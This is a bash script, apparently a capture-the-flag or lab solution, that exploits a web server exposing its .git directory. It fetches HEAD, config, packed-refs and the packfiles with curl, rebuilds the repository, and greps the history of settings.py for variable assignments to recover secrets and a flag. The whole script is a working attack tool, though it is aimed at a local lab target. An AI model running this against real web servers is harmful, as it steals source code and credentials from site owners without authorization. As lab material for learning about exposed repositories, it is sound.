#!/usr/bin/env bash
# 41 Exposed .git from a Kali terminal: confirm with curl, then download with wget (or git-dumper) and read
# the history. Refs are packed, so follow objects/info/packs to the packfile.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
R=http://localhost:5000/deploy
curl -s $R/.git/HEAD
W=$(mktemp -d); mkdir -p $W/repo/.git/{refs/heads,refs/tags,objects/pack,objects/info}; cd $W/repo/.git
for f in HEAD config packed-refs objects/info/packs; do curl -sf -o "$f" "$R/.git/$f" || echo "    missing: $f"; done
for p in $(grep -o 'pack-[0-9a-f]*.pack' objects/info/packs); do
  curl -sf -o objects/pack/$p "$R/.git/objects/pack/$p"; curl -sf -o objects/pack/${p%.pack}.idx "$R/.git/objects/pack/${p%.pack}.idx"
done
cd ..; git log --oneline --all
git log -p --all -- settings.py | grep -E '^[-+][A-Z_]+' | tee /tmp/wk/w41
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w41 | head -1)"
